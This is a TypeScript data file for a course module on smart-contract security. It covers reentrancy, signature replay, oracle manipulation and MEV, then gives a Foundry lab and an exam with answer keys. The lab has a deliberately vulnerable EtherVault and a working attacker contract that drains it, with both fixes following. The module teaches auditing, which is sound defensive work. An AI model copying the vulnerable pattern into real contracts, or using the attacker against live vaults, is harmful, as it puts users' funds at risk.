import type { Module } from "../types";

export const security: Module = {
  slug: "security",
  phase: "tokens",
  title: "Security: think like an attacker",
  tagline: "Exploit real bug classes in Foundry, fix them, and write your first audit-style report. Security awareness is what separates junior from senior rates.",
  hours: "8–10 hrs",
  outcomes: [
    "Exploit and fix single-function, cross-function and read-only reentrancy",
    "Spot missing access control, unprotected initializers and signature replay",
    "Explain oracle manipulation with flash loans and how TWAPs and Chainlink mitigate it",
    "Protect users from MEV with slippage limits, deadlines and commit-reveal",
    "Run Slither and triage its output",
    "Write a finding with severity, impact, proof of concept and recommendation",
  ],
  lessons: [
    {
      slug: "reentrancy",
      title: "Reentrancy in all its forms",
      minutes: 20,
      summary: "Any external call hands control to code you don't own. Assume it calls you back.",
      blocks: [
        { kind: "demo", id: "reentrancy" },
        { kind: "code", snippet: { lang: "solidity", file: "EtherVault.sol", code: `function withdraw() external {
    uint256 amount = balances[msg.sender];
    require(amount > 0, "nothing");
    (bool ok, ) = msg.sender.call{value: amount}("");
    require(ok, "send failed");
    balances[msg.sender] = 0;
}`, highlight: [4, 6] } },
        { kind: "p", text: "The attacker's `receive()` calls `withdraw()` again while `balances[attacker]` still holds the old value. Each nested call pays out again until the vault is empty. Then the stack unwinds and sets the balance to zero many times over, which is far too late." },
        { kind: "h", text: "Variants that bypass naive fixes" },
        { kind: "terms", items: [
          ["Cross-function", "Re-enter a **different** function (`transfer`) that reads the not-yet-updated balance"],
          ["Cross-contract", "Two contracts share state (vault + token). Re-enter the other one"],
          ["Read-only", "Re-enter a **view** (e.g. `getPrice()`) that another protocol trusts mid-update. Hit Curve-based lenders in 2023"],
          ["Token hooks", "ERC-777 `tokensReceived`, ERC-721 `onERC721Received` and ERC-1155 callbacks are external calls too"],
        ] },
        { kind: "h", text: "Defences, in order" },
        { kind: "list", ordered: true, items: [
          "**Checks-Effects-Interactions** everywhere. Update state before any external call.",
          "**`nonReentrant`** on every state-changing external function that makes external calls. OpenZeppelin v5 also ships `ReentrancyGuardTransient`, which uses EIP-1153 transient storage and is much cheaper.",
          "Keep views consistent: a lock that also guards views, or don't let views expose mid-update state.",
          "Pull payments: users withdraw, you never push in loops.",
        ] },
      ],
    },
    {
      slug: "access-control-signatures",
      title: "Access control, initializers and signatures",
      minutes: 18,
      summary: "The boring bugs that cause the biggest losses.",
      blocks: [
        { kind: "p", text: "Access control failures top the OWASP Smart Contract Top 10 by dollars lost. These are not clever exploits: they are missing checks." },
        { kind: "list", items: [
          "**Missing modifier**: `function setFeeRecipient(address r) external` with no `onlyOwner`. Grep every external and public state-changing function and ask: who may call this?",
          "**Unprotected initializer**: proxies use `initialize()` instead of constructors. If anyone can call it first, they become owner. Use OpenZeppelin `Initializable`, and call `_disableInitializers()` in the implementation's constructor.",
          "**tx.origin auth**: phishable through an intermediate contract.",
          "**Single EOA owner**: one leaked key equals total loss. Use a multisig plus timelock for admin actions.",
        ] },
        { kind: "h", text: "Signature pitfalls" },
        { kind: "code", snippet: { lang: "solidity", file: "Claim.sol", code: `function claim(uint256 amount, bytes calldata sig) external {
    bytes32 digest = _hashTypedDataV4(keccak256(abi.encode(CLAIM_TYPEHASH, msg.sender, amount, nonces[msg.sender]++, block.chainid)));
    address signer = ECDSA.recover(digest, sig);
    if (signer != trustedSigner) revert BadSignature();
    _pay(msg.sender, amount);
}`, highlight: [2, 3] } },
        { kind: "terms", items: [
          ["Replay", "No nonce means the same signature works forever. Include and consume a nonce"],
          ["Cross-chain replay", "Include chainId, which EIP-712's domain does for you"],
          ["Cross-contract replay", "Include `verifyingContract` (EIP-712 domain)"],
          ["Missing binding", "Sign `msg.sender` or the recipient, or anyone can front-run and use your signature"],
          ["Malleability", "Raw `ecrecover` accepts two valid `s` values. OZ `ECDSA.recover` enforces low-s"],
          ["ecrecover → address(0)", "Invalid signatures return 0. If `trustedSigner` is unset (0), everything passes"],
        ] },
      ],
    },
    {
      slug: "oracles-mev",
      title: "Oracles, flash loans and MEV",
      minutes: 20,
      summary: "Prices can be moved inside one transaction, and transactions can be reordered around yours.",
      blocks: [
        { kind: "p", text: "A **flash loan** lends millions with no collateral, as long as it is repaid in the same transaction. That means any attacker temporarily has whale capital. If your protocol reads a price from an AMM's current reserves (`reserve1 / reserve0`), the attacker can borrow, swap to skew the pool, call your protocol at the fake price, swap back and repay, all atomically." },
        { kind: "compare", left: "Fragile price source", right: "Robust alternative", rows: [
          ["AMM spot price (`getReserves`)", "Chainlink Data Feeds (aggregated, off-chain sourced)"],
          ["Single DEX pool", "Uniswap v3 TWAP over 30+ min, with sufficient liquidity"],
          ["Trusting `latestAnswer()` blindly", "Check `updatedAt` staleness, `answer > 0`, the L2 sequencer uptime feed and decimals"],
          ["Balance-based share price", "Internal accounting, plus virtual shares against donation attacks"],
        ] },
        { kind: "code", snippet: { lang: "solidity", file: "PriceFeed.sol", code: `function ethUsd() public view returns (uint256 price8) {
    (, int256 answer, , uint256 updatedAt, ) = feed.latestRoundData();
    if (answer <= 0) revert BadPrice();
    if (block.timestamp - updatedAt > 1 hours) revert StalePrice(updatedAt);
    return uint256(answer);
}`, highlight: [3, 4] } },
        { kind: "h", text: "MEV: your transaction is public before it's mined" },
        { kind: "list", items: [
          "**Front-running**: a bot sees your profitable tx in the mempool and submits the same thing with a higher tip.",
          "**Sandwich**: the bot buys before your swap (raising the price) and sells right after. You get the worst price your slippage allows.",
          "**Defences**: a user-set `minAmountOut` (slippage), a `deadline`, private mempools (Flashbots Protect, MEV Blocker), commit-reveal for auctions and mints, and batch auctions.",
        ] },
        { kind: "callout", tone: "bridge", title: "Like a race condition you can't lock", text: "In Web2 you'd wrap check-then-act in a DB transaction. On-chain, ordering between transactions is controlled by block builders who profit from reordering. Design every price-sensitive function to take explicit user bounds." },
      ],
    },
    {
      slug: "audit-process",
      title: "How audits are actually done",
      minutes: 16,
      summary: "Scope, threat model, manual review, tools, PoCs and a report people can act on.",
      blocks: [
        { kind: "list", ordered: true, items: [
          "**Scope and context**: read the docs and specs. List the actors, the assets held, the privileged roles and the external dependencies (oracles, tokens).",
          "**Threat model**: for each asset, how could someone steal it, freeze it, or make the protocol insolvent?",
          "**Tools first** (cheap): `slither .`, compiler warnings, and `forge coverage` for untested branches.",
          "**Line-by-line manual review**: every external call, every `unchecked` block, every division, every loop, every role check.",
          "**Prove it**: every finding gets a Foundry PoC test that fails before the fix and passes after.",
          "**Report**: severity = impact × likelihood, then description, impact, PoC and recommendation.",
        ] },
        { kind: "code", snippet: { lang: "text", file: "findings/H-01.md", code: `## [H-01] Reentrancy in EtherVault.withdraw drains all deposits

Severity: High   Impact: High (loss of all funds)   Likelihood: High (permissionless)

### Description
withdraw() sends ETH via call before zeroing balances[msg.sender].
A contract receiver re-enters withdraw() and is paid repeatedly.

### Proof of concept
test/exploits/Reentrancy.t.sol::test_Exploit drains 11 ETH with a 1 ETH deposit.

### Recommendation
Apply checks-effects-interactions (zero the balance before the call)
and add OpenZeppelin ReentrancyGuard to withdraw().` } },
        { kind: "callout", tone: "tip", title: "Practice grounds", text: "**Ethernaut** (OpenZeppelin) teaches one bug per level. **Damn Vulnerable DeFi** has realistic DeFi scenarios in Foundry. Then read **Solodit** findings and enter a **Code4rena** or **Cantina** contest: real code, real reports, and a public track record." },
      ],
    },
  ],
  lab: {
    title: "Exploit, fix and report",
    intro: "You drain a vulnerable vault with an attacker contract, prove it in a test, fix it two ways, run Slither, and write the finding. Then you clear the first Ethernaut levels.",
    repo: "web3-learning/05-security",
    steps: [
      {
        title: "The vulnerable vault",
        body: ["Create a new Foundry project with OpenZeppelin installed (same as Module 4), then add the vault."],
        snippets: [{ lang: "solidity", file: "src/EtherVault.sol", code: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

contract EtherVault {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing");
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}` }],
      },
      {
        title: "Write the attacker",
        body: ["The attacker deposits 1 ETH, withdraws, and its `receive()` re-enters for as long as the vault can still pay `msg.value`."],
        snippets: [{ lang: "solidity", file: "test/exploits/Attacker.sol", code: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {EtherVault} from "../../src/EtherVault.sol";

contract Attacker {
    EtherVault public immutable vault;
    address public immutable owner;

    constructor(EtherVault vault_) {
        vault = vault_;
        owner = msg.sender;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) vault.withdraw();
    }

    function loot() external {
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok);
    }
}`, highlight: [20, 21] }],
      },
      {
        title: "Prove the exploit",
        body: ["A victim deposits 10 ETH. The attacker turns 1 ETH into 11, a net profit of 10. Run it with `-vvvv` and read the nested trace: you'll see `withdraw` called 11 levels deep."],
        snippets: [{ lang: "solidity", file: "test/exploits/Reentrancy.t.sol", code: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {EtherVault} from "../../src/EtherVault.sol";
import {Attacker} from "./Attacker.sol";

contract ReentrancyTest is Test {
    EtherVault vault;
    address victim = makeAddr("victim");

    function setUp() public {
        vault = new EtherVault();
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
    }

    receive() external payable {}

    function test_Exploit() public {
        uint256 before = address(this).balance;
        Attacker attacker = new Attacker(vault);
        attacker.attack{value: 1 ether}();
        attacker.loot();
        assertEq(address(vault).balance, 0);
        assertEq(address(this).balance - before, 10 ether);
    }
}` }, { lang: "bash", file: "terminal", code: `forge test --mt test_Exploit -vvvv` }],
        expect: "The vault ends at 0 and the trace shows deeply nested `EtherVault::withdraw()` calls.",
      },
      {
        title: "Fix #1: Checks-Effects-Interactions",
        body: ["Move the effect above the interaction. Then flip the test: the attack must now revert. The nested `withdraw` hits `nothing`, so the attacker's `receive` reverts, so `call` returns false, so `send failed`."],
        snippets: [{ lang: "diff", file: "src/EtherVault.sol", code: `     function withdraw() external {
         uint256 amount = balances[msg.sender];
         require(amount > 0, "nothing");
+        balances[msg.sender] = 0;
         (bool ok, ) = msg.sender.call{value: amount}("");
         require(ok, "send failed");
-        balances[msg.sender] = 0;
     }` }, { lang: "solidity", file: "test/exploits/Reentrancy.t.sol", code: `    function test_AttackFailsAfterFix() public {
        Attacker attacker = new Attacker(vault);
        vm.expectRevert(bytes("send failed"));
        attacker.attack{value: 1 ether}();
        assertEq(address(vault).balance, 10 ether);
    }` }],
      },
      {
        title: "Fix #2: defence in depth with a guard",
        body: ["Keep CEI and add OpenZeppelin's transient-storage guard. Both fixes together are what auditors want to see on any function that makes external calls."],
        snippets: [{ lang: "solidity", file: "src/EtherVault.sol", code: `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {ReentrancyGuardTransient} from "@openzeppelin/contracts/utils/ReentrancyGuardTransient.sol";

contract EtherVault is ReentrancyGuardTransient {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "nothing");
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "send failed");
    }
}` }, { lang: "toml", file: "foundry.toml", code: `evm_version = "cancun"` }],
        expect: "`test_AttackFailsAfterFix` still passes. Transient storage needs the Cancun EVM or later.",
      },
      {
        title: "Run Slither",
        body: ["Slither is Trail of Bits' static analyzer. Run it against the **unfixed** vault first (git stash your fix), then against the fixed one. Learn to triage: many findings are informational or false positives."],
        snippets: [{ lang: "bash", file: "terminal", code: `pipx install slither-analyzer
slither . --filter-paths "lib|test"
slither . --print human-summary` }],
        expect: "On the unfixed vault, Slither reports `reentrancy-eth` on `EtherVault.withdraw()`.",
      },
      {
        title: "Write the finding",
        body: ["Create `audits/SELF_AUDIT.md` using the H-01 template from lesson 4. Then audit your own PiggyBank and ScratchToken from Modules 2–4: at least one Low or Informational finding each, even if it's just 'missing zero-address check' or 'event missing for X'."],
      },
      {
        title: "Ethernaut levels 1–10",
        body: ["Play at ethernaut.openzeppelin.com on Sepolia with your dev wallet. Solve each level with a Foundry script or test rather than the browser console. Keep notes on the bug class for each level in `ethernaut/NOTES.md`."],
        snippets: [{ lang: "solidity", file: "script/ethernaut/Fallback.s.sol", code: `contract SolveFallback is Script {
    function run() external {
        IFallback level = IFallback(vm.envAddress("LEVEL"));
        vm.startBroadcast();
        level.contribute{value: 0.0001 ether}();
        (bool ok, ) = address(level).call{value: 1 wei}("");
        require(ok);
        level.withdraw();
        vm.stopBroadcast();
    }
}` }],
        expect: "Fallback, Fal1out, Coin Flip, Telephone, Token, Delegation, Force, Vault, King and Re-entrancy are solved and noted.",
      },
    ],
    challenges: [
      "Write a cross-function reentrancy: add `transfer(address to, uint256 amt)` to the CEI-fixed vault (without the guard) and exploit it from `receive()`.",
      "Build a toy lending pool that prices collateral from a Uniswap-style pool's reserves, then exploit it with a simulated flash loan in a fork test.",
      "Solve Damn Vulnerable DeFi: Unstoppable, Naive Receiver, Truster and Side Entrance.",
      "Pick a recent Code4rena report, reproduce one High finding as a Foundry PoC, and write it up in your own words.",
    ],
  },
  exam: [
    { q: "What is the root cause of classic reentrancy?", options: ["Using call instead of transfer", "Updating state after an external call", "Not using events", "High gas limits"], answer: 1, why: "If state is updated after the external call, a re-entering call sees stale state. CEI fixes the ordering." },
    { q: "What is read-only reentrancy?", options: ["Reentrancy into a view function that another protocol trusts while state is mid-update", "Reentrancy that can't change state, so it's harmless", "Reading private storage", "A Solidity compiler bug"], answer: 0, why: "A view can return inconsistent values mid-update. A third-party protocol that trusts it (e.g. for pricing) gets exploited." },
    { q: "A proxy's `initialize()` has no access control and wasn't called at deploy. What's the risk?", options: ["None, since it's only an initializer", "Anyone can call it first and become owner", "Gas waste", "The proxy won't compile"], answer: 1, why: "Initializers replace constructors. If left callable, the first caller sets the critical state." },
    { q: "Why is `ecrecover` returning address(0) dangerous?", options: ["It costs extra gas", "If the expected signer is unset (zero), invalid signatures pass the check", "It reverts the tx", "It leaks the private key"], answer: 1, why: "Invalid signatures recover to 0. Comparing against an uninitialized signer variable makes every signature 'valid'. Use ECDSA.recover, which reverts." },
    { q: "Why is using an AMM's current reserves as a price oracle dangerous?", options: ["Reserves are private", "A flash loan can skew reserves within the same transaction", "Reserves update only daily", "It costs too much gas"], answer: 1, why: "Spot price is manipulable atomically with borrowed capital. Use Chainlink or a TWAP." },
    { q: "Which check belongs on a Chainlink `latestRoundData` read?", options: ["answer > 0 and updatedAt not stale", "roundId == 0", "decimals == 18", "No checks needed"], answer: 0, why: "Validate that the price is positive and fresh (and the sequencer is up on L2s) before using it." },
    { q: "What protects a swap from a sandwich attack?", options: ["A higher gas limit", "A user-specified minAmountOut and deadline", "Using transfer", "Emitting events"], answer: 1, why: "Slippage bounds cap how much value a sandwich can extract. The deadline stops stale execution." },
    { q: "How is finding severity usually determined?", options: ["Lines of code affected", "Impact combined with likelihood", "Number of tools that flag it", "Auditor seniority"], answer: 1, why: "Severity matrices combine impact (funds lost or frozen) with likelihood (preconditions, permissions)." },
  ],
  interview: [
    { q: "Explain reentrancy and how you prevent it.", a: "When a contract makes an external call before finishing its state updates, the callee can call back in and act on stale state, like withdrawing the same balance repeatedly. I prevent it with checks-effects-interactions, a nonReentrant guard (the transient-storage version is cheap now) on functions that make external calls, and pull-payment patterns. I also watch for cross-function, cross-contract and read-only variants, and token callbacks like ERC-721 safeTransfer." },
    { q: "How would you design a price oracle for a lending protocol?", a: "Primary source is a Chainlink feed, validated for positive answer, staleness against the feed's heartbeat, and on L2 the sequencer uptime feed with a grace period. Possibly a TWAP from a deep Uniswap v3 pool as a sanity bound, with circuit breakers if the two deviate. Never AMM spot reserves, which are flash-loan manipulable. Decimals normalized explicitly, and admin changes to feeds behind a timelock." },
    { q: "What do you look for first when reviewing a contract?", a: "Where the money is and who can move it. I list privileged functions and check each has the right access control. Then every external call for reentrancy and unchecked returns, every price or oracle input, every division for rounding direction and divide-by-zero, signature verification for replay and binding, initializers on upgradeable contracts, and loops over unbounded arrays. Then I run Slither and check test coverage for untested branches." },
    { q: "Walk me through a finding you wrote.", a: "Use your SELF_AUDIT.md: give the title, why the severity is what it is (impact × likelihood), the root cause in one sentence, the Foundry PoC that reproduces it, and the fix. Then mention you verified the PoC fails after the fix. Concrete and reproducible beats dramatic." },
  ],
  checkpoint: "Exploit and both fixes are proven in tests, Slither runs clean on the fixed vault, SELF_AUDIT.md covers your Modules 2–4 contracts, and Ethernaut 1–10 are solved via scripts.",
};
